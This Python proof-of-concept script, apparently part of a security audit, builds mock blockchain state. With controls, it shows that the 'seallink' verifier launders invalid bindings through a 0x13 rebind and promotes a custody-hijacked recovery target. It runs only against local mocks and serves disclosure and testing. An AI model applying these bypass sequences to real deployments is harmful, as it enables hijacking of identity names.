#!/usr/bin/env python3
"""PoC for H-23 [BLOCKER — Class I (sub-parts 3, 4a, 4b) + Class II (sub-parts 1, 2, 5)]:
1. Class I (4a): Alien link.origin (H-3) and malformed SLNK (bad_hs) on B_1 are
   100% laundered by 0x13 voluntary rebind onto clean B_2 -> ADMIT!
2. Class I (4b): Owner-authored critical forward-only 0x15..0x1f frame on B_1 in
   (h_13, h_13 + D] is 100% laundered by 0x13 maturity onto B_2 -> ADMIT!
   (L9391 only checks cur_fwd_hs at [0, h_13]; Phase 2 L9202-9278 never checks B_1!)
3. Class I (3): Custody break (non-SIGHASH_ALL) on 0x0c target_reg in (h_rec, h_promo]
   is unchecked by _promote_pending_rec (L8240-8325) -> irreversibly promotes hijacked
   target_reg & kills honest B_1 (ORIGIN_BINDING_INVALID instead of aborted_rec_invalid)!
4. Class II (1, 2, 5): Empirically confirm tools/ defends B_1 custody break on 0x13
   (L8468), broken-custody 0x10 veto (L8080), and same-block alien link.origin in
   Phase-1 Step-3 activation block (L7057), even though SPEC-04 §6.1 omits all three.

Spec citations:
  - spec/SPEC-02-ledger-and-names.md §3.3(4)-(5) (L155-156), §5.2(3) (L272)
  - spec/SPEC-04-origin-and-guardianship.md §2.2(3) (L62), §6 (L209-217), §6.1 (L243, L248, L256-260)
Impl citations:
  - tools/seallink_verifier.py L7057, L8080, L8240-8325, L8468, L9202-9278, L9391, L9529-9533
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "300602010102010101"


def kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h23:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(label: str) -> str:
    return sl.sha256(f"poc-h23:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def make_chain(tip_h: int = 750500, now: int = 1770000000) -> dict[str, Any]:
    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": ftx,
        "_fund_k": fk,
    }


def w_in(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None, version: int | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_in(ch)],
        "outputs": outs,
    }
    if version is not None:
        tx["version"] = version
    ch["txs"][txid] = tx


def add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int, upd_h: int, extra_updates: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def make_fwd_0x15_frame() -> str:
    inner = b"\x01" + b"\xbb" * 32 + b"\x00"
    return (bytes([0x6A, 0x05]) + b"SLNK\x15" + bytes([len(inner)]) + inner).hex()


def make_malformed_slnk_frame() -> str:
    # Truncated SLNK 0x0b frame (invalid length) -> triggers bad_hs (CHAIN_FRAME_INVALID)
    return (bytes([0x6A, 0x05]) + b"SLNK\x0b" + b"\x02\x01\x02").hex()


def build_base() -> tuple[sv.Tier1Verifier, dict[str, Any], dict[str, Any], dict[str, Any]]:
    ch = make_chain(tip_h=750500)
    ki_o, ki_cred = kp("iss-o"), kp("iss-cred")
    kb1, kb2, katt, kvic_rec = kp("b1"), kp("b2"), kp("att"), kp("vic-rec")
    k_bs, k_ss, kd, ka = kp("bseal"), kp("sseal"), kp("disp"), kp("arb")

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, first_h=748000, upd_h=748100)

    rec_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    rec_spk_b, rec_ws = sl.compile_script_policy(rec_pol)
    assert rec_ws is not None
    rec_spk = rec_spk_b.hex()

    bseal_tx, sseal_tx, rseal_tx = h32("bseal-tx"), h32("sseal-tx"), h32("rseal-tx")
    add_tx(ch, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": rec_spk, "value_sat": 1000}})

    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/b1", "intended_owner_policy": kb1["owner_pol"]},
        "genesis": GENESIS,
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": rec_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": h32("req-1"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kb1["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1_reg = {"txid": h32("b1-fu"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/b1",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb1["owner_pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = h32("bind-tx")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(
        ch, bind_tx, 748500, {},
        inputs=[w_in(ch, bseal_tx, 0, key_info=k_bs)],
        opreturn_hex=sl.encode_opreturn(0x0c, b1_id, reg_txid_hex=b1_reg["txid"], reg_vout=0).hex(),
    )

    b2_reg = {"txid": h32("b2-fu"), "vout": 0}
    offer_tx = h32("b2-offer")
    b2_obj = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": offer_tx, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS,
        "name": "id/b2",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb2["owner_pol"],
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)
    tx13_id = h32("b1-tx13")
    frame_13 = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=b2_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()

    b2_nrec = add_name(ch, "id/b2", b2_reg, kb2["owner_pol"], {}, first_h=748700, upd_h=748800, extra_updates=[
        {"txid": offer_tx, "confirmed_height": 748900, "value": {}},
        {"txid": h32("b2-step3"), "confirmed_height": 749150, "value": {"link": {"origin": oid}}},
    ])
    add_tx(ch, offer_tx, 748900, {"1": {"script_pubkey_hex": kb2["p2wpkh_spk"], "value_sat": 1000}}, inputs=[w_in(ch, b2_nrec["updates"][1]["txid"], 0, key_info=kb2)], version=0x7100)
    add_tx(ch, tx13_id, 749000, {}, inputs=[w_in(ch), w_in(ch, offer_tx, 1, key_info=kb2)], opreturn_hex=frame_13, version=0x7100)

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ob = {
        "name_binding": b1_obj,
        "name_binding_txid": bind_tx,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "voluntary_rebind_bindings": [b2_obj],
    }
    meta = {
        "oid": oid, "b1_id": b1_id, "b1_reg": b1_reg, "b2_reg": b2_reg, "b2_id": b2_id,
        "kb1": kb1, "kb2": kb2, "katt": katt, "kvic_rec": kvic_rec,
        "offer_tx": offer_tx, "tx13_id": tx13_id, "frame_13": frame_13,
        "rseal_tx": rseal_tx, "rec_pol": rec_pol, "rec_spk": rec_spk, "rec_ws": rec_ws,
    }
    return v, ch, ob, meta


def main() -> None:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema must be enabled"
    v, base_ch, base_ob, meta = build_base()
    oid, b1_id = meta["oid"], meta["b1_id"]
    kb1, kb2, katt, kvic_rec = meta["kb1"], meta["kb2"], meta["katt"], meta["kvic_rec"]
    other_oid = h32("alien-other-origin-id")

    # ==================================================================
    # EXPLOIT 4a [Class I]: Alien link.origin (H-3) + malformed SLNK (bad_hs)
    # on B_1 laundered via unilateral 0x13 -> B_2!
    # ==================================================================
    ch_4a = copy.deepcopy(base_ch)
    add_name(ch_4a, "id/b1", meta["b1_reg"], kb1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600, extra_updates=[
        {"txid": h32("b1-alien"), "confirmed_height": 748800, "value": {"link": {"origin": other_oid}}},
        {"txid": h32("b1-bad-slnk"), "confirmed_height": 748850, "value": {}, "opreturn_hex": make_malformed_slnk_frame()},
        {"txid": meta["tx13_id"], "confirmed_height": 749000, "value": {}, "opreturn_hex": meta["frame_13"]},
    ])
    # Negative control BEFORE 0x13: B_1 is refused (CHAIN_FRAME_INVALID / ORIGIN_BINDING_INVALID)!
    _, err_4a_ctrl = v.verify_origin_and_status(base_ob, clean_ch(ch_4a), at_height=748860)
    assert err_4a_ctrl == "CHAIN_FRAME_INVALID", err_4a_ctrl
    _, err_4a_ctrl_alien = v.verify_origin_and_status(base_ob, clean_ch(ch_4a), at_height=748810)
    assert err_4a_ctrl_alien == "ORIGIN_BINDING_INVALID", err_4a_ctrl_alien
    # Positive exploit AFTER 0x13 maturity + Step-3: BOTH alien link.origin AND malformed SLNK on B_1 are 100% LAUNDERED -> ADMIT!
    st_4a, err_4a = v.verify_origin_and_status(base_ob, clean_ch(ch_4a))
    assert err_4a is None and st_4a is not None and st_4a["binding"]["name"] == "id/b2", (st_4a, err_4a)
    print(f"PASS [Class-I exploit-4a]: Alien link.origin & bad SLNK on B_1 (refused {err_4a_ctrl_alien}/{err_4a_ctrl}) 100% laundered via 0x13 -> ADMIT on {st_4a['binding']['name']}")

    # ==================================================================
    # EXPLOIT 4b [Class I]: Owner-authored forward-only critical 0x15 on B_1
    # confirmed in (h_13, h_13 + D] (e.g. h = 749050) is 100% LAUNDERED via 0x13 -> B_2!
    # ==================================================================
    ch_4b = copy.deepcopy(base_ch)
    add_name(ch_4b, "id/b1", meta["b1_reg"], kb1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600, extra_updates=[
        {"txid": meta["tx13_id"], "confirmed_height": 749000, "value": {}, "opreturn_hex": meta["frame_13"]},
        {"txid": h32("b1-fwd-0x15-mid"), "confirmed_height": 749050, "value": {}, "opreturn_hex": make_fwd_0x15_frame()},
    ])
    # Positive exploit: at tip after maturity + Step-3, 0x15 on B_1 at h=749050 is completely erased -> ADMIT on B_2!
    st_4b, err_4b = v.verify_origin_and_status(base_ob, clean_ch(ch_4b))
    assert err_4b is None and st_4b is not None and st_4b["binding"]["name"] == "id/b2", (st_4b, err_4b)
    # Negative control: if 0x15 landed BEFORE h_13 (at 748950), L9391 blocks 0x13 and L9533 refuses ORIGIN_STATUS_INCOMPLETE
    ch_4b_ctrl = copy.deepcopy(base_ch)
    add_name(ch_4b_ctrl, "id/b1", meta["b1_reg"], kb1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600, extra_updates=[
        {"txid": h32("b1-fwd-0x15-pre"), "confirmed_height": 748950, "value": {}, "opreturn_hex": make_fwd_0x15_frame()},
        {"txid": meta["tx13_id"], "confirmed_height": 749000, "value": {}, "opreturn_hex": meta["frame_13"]},
    ])
    _, err_4b_ctrl = v.verify_origin_and_status(base_ob, clean_ch(ch_4b_ctrl))
    assert err_4b_ctrl == "ORIGIN_STATUS_INCOMPLETE", err_4b_ctrl
    print(f"PASS [Class-I exploit-4b]: Critical forward-only 0x15 on B_1 in (h_13, h_13+D] 100% laundered via 0x13 -> ADMIT (control pre-h_13 -> {err_4b_ctrl})")

    # ==================================================================
    # EXPLOIT 3 [Class I]: Custody break (non-SIGHASH_ALL P_vic -> P_att) on 0x0c
    # target_reg during (h_rec, h_promo] is unchecked by _promote_pending_rec (L8240-8325)
    # -> promotes hijacked target_reg & kills honest B_1 (ORIGIN_BINDING_INVALID
    # instead of aborted_rec_invalid preserving B_1)!
    # ==================================================================
    ch_3 = copy.deepcopy(base_ch)
    add_name(ch_3, "id/b1", meta["b1_reg"], kb1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600)
    rec_reg = {"txid": h32("rec-target-fu"), "vout": 0}
    add_name(ch_3, "id/rec-hijacked", rec_reg, kvic_rec["owner_pol"], {"link": {"origin": oid}}, first_h=748950, upd_h=748960, extra_updates=[
        # Custody break inside (h_rec=749000, h_promo=749144]: non-SIGHASH_ALL transfer P_vic -> P_att
        {"txid": h32("rec-steal"), "confirmed_height": 749050, "owner_policy": katt["owner_pol"], "value": {}, "sighash_bytes": [0x81]},
        # Attacker self-updates restoring writer_verified=True
        {"txid": h32("rec-att-self"), "confirmed_height": 749060, "owner_policy": katt["owner_pol"], "value": {"link": {"origin": oid}}, "sighash_bytes": [0x01]},
    ])
    rec_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/rec-hijacked",
        "network": "main",
        "next_recovery_policy": meta["rec_pol"],
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kvic_rec["owner_pol"],
        "registration": rec_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    rec_id = sl.object_id(rec_obj)
    rec_tx = h32("rec-tx-0x0c")
    ch_3["txs"][meta["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_tx
    add_tx(
        ch_3, rec_tx, 749000,
        {"1": {"script_pubkey_hex": meta["rec_spk"], "value_sat": 1000}},
        inputs=[{"prev_txid": meta["rseal_tx"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, meta["rec_ws"].hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0c, rec_id, reg_txid_hex=rec_reg["txid"], reg_vout=0).hex(),
    )
    ob_3 = {**base_ob, "recovery_bindings": [rec_obj]}
    # Positive exploit: _promote_pending_rec promotes hijacked target_reg (superseding honest B_1!),
    # and then post-loop custody check returns ORIGIN_BINDING_INVALID (killing honest B_1!)
    st_3, err_3 = v.verify_origin_and_status(ob_3, clean_ch(ch_3))
    assert st_3 is None and err_3 == "ORIGIN_BINDING_INVALID", (st_3, err_3)
    # Also confirm assert_binding_id=b1_id explicitly proves B_1 was superseded by promoted hijacked target_reg!
    st_3_b1, err_3_b1 = v.verify_origin_and_status(ob_3, clean_ch(ch_3), assert_binding_id=b1_id)
    assert err_3_b1 == "ORIGIN_BINDING_INVALID", err_3_b1
    # Negative control: if target_reg was clean (no custody break), 0x0c promotes cleanly -> ADMIT on id/rec-hijacked!
    ch_3_ctrl = copy.deepcopy(ch_3)
    add_name(ch_3_ctrl, "id/rec-hijacked", rec_reg, kvic_rec["owner_pol"], {"link": {"origin": oid}}, first_h=748950, upd_h=748960)
    st_3_ctrl, err_3_ctrl = v.verify_origin_and_status(ob_3, clean_ch(ch_3_ctrl))
    assert err_3_ctrl is None and st_3_ctrl is not None and st_3_ctrl["binding"]["name"] == "id/rec-hijacked", (st_3_ctrl, err_3_ctrl)
    print(f"PASS [Class-I exploit-3]: Custody-broken 0x0c target_reg promoted instead of aborted_rec_invalid, killing honest B_1 -> {err_3} (clean target -> ADMIT)")

    # ==================================================================
    # CLASS II VERIFICATIONS (sub-parts 1, 2, 5):
    # Confirm tools/ defends in code while SPEC-04 §6.1 omits them:
    #   (1) B_1 custody break -> 0x13 rejected by L8468 pref_broken
    #   (2) Broken-custody B_1 -> 0x10 veto ignored by L8080 pref_brk
    #   (5) Same-block u_0(alien), u_1(origin_id) in Phase-1 activation blocked by L7057
    # ==================================================================
    # (1) B_1 custody break before 0x13
    ch_c2_1 = copy.deepcopy(base_ch)
    tx13_att = h32("b1-tx13-att")
    add_name(ch_c2_1, "id/b1", meta["b1_reg"], kb1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600, extra_updates=[
        {"txid": h32("b1-steal"), "confirmed_height": 748800, "owner_policy": katt["owner_pol"], "value": {}, "sighash_bytes": [0x81]},
        {"txid": h32("b1-att-self"), "confirmed_height": 748850, "owner_policy": katt["owner_pol"], "value": {}, "sighash_bytes": [0x01]},
        {"txid": tx13_att, "confirmed_height": 749000, "owner_policy": katt["owner_pol"], "value": {}, "sighash_bytes": [0x01], "opreturn_hex": meta["frame_13"]},
    ])
    add_tx(ch_c2_1, tx13_att, 749000, {}, inputs=[w_in(ch_c2_1, key_info=katt), w_in(ch_c2_1, meta["offer_tx"], 1, key_info=kb2)], opreturn_hex=meta["frame_13"], version=0x7100)
    _, err_c2_1 = v.verify_origin_and_status(base_ob, clean_ch(ch_c2_1))
    assert err_c2_1 == "ORIGIN_BINDING_INVALID", f"Expected L8468 to block custody-broken B_1 0x13, got {err_c2_1}"

    # (2) Broken-custody thief 0x10 veto against clean 0x0c rescue
    ch_c2_2 = copy.deepcopy(ch_3_ctrl)
    add_name(ch_c2_2, "id/b1", meta["b1_reg"], kb1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600, extra_updates=[
        {"txid": h32("b1-steal-2"), "confirmed_height": 748800, "owner_policy": katt["owner_pol"], "value": {}, "sighash_bytes": [0x81]},
        {"txid": h32("b1-att-self-2"), "confirmed_height": 748850, "owner_policy": katt["owner_pol"], "value": {}, "sighash_bytes": [0x01]},
        {"txid": h32("b1-att-0x10"), "confirmed_height": 749050, "owner_policy": katt["owner_pol"], "value": {}, "sighash_bytes": [0x01], "opreturn_hex": sl.encode_opreturn(0x10, rec_id).hex()},
    ])
    st_c2_2, err_c2_2 = v.verify_origin_and_status(ob_3, clean_ch(ch_c2_2))
    assert err_c2_2 is None and st_c2_2 is not None and st_c2_2["binding"]["name"] == "id/rec-hijacked", (st_c2_2, err_c2_2)

    # (5) Same-block u_0(alien), u_1(origin_id) in Phase-1 Step-3 activation block (H = 749150 > h_13 + D = 749144)
    ch_c2_5 = copy.deepcopy(base_ch)
    add_name(ch_c2_5, "id/b1", meta["b1_reg"], kb1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600, extra_updates=[
        {"txid": meta["tx13_id"], "confirmed_height": 749000, "value": {}, "opreturn_hex": meta["frame_13"]},
    ])
    add_name(ch_c2_5, "id/b2", meta["b2_reg"], kb2["owner_pol"], {}, first_h=748700, upd_h=748800, extra_updates=[
        {"txid": meta["offer_tx"], "confirmed_height": 748900, "value": {}},
        {"txid": h32("b2-s3-alien"), "confirmed_height": 749150, "value": {"link": {"origin": other_oid}}},
        {"txid": h32("b2-s3-real"), "confirmed_height": 749150, "value": {"link": {"origin": oid}}},
    ])
    _, err_c2_5 = v.verify_origin_and_status(base_ob, clean_ch(ch_c2_5))
    assert err_c2_5 == "ORIGIN_BINDING_INVALID", err_c2_5
    print(f"PASS [Class-II sub-parts 1/2/5]: tools/ defends B_1 custody-break 0x13 ({err_c2_1}), broken-custody 0x10 ({st_c2_2['binding']['name']}), same-block Phase-1 alien ({err_c2_5}) — omitted from SPEC-04 §6.1!")


if __name__ == "__main__":
    main()
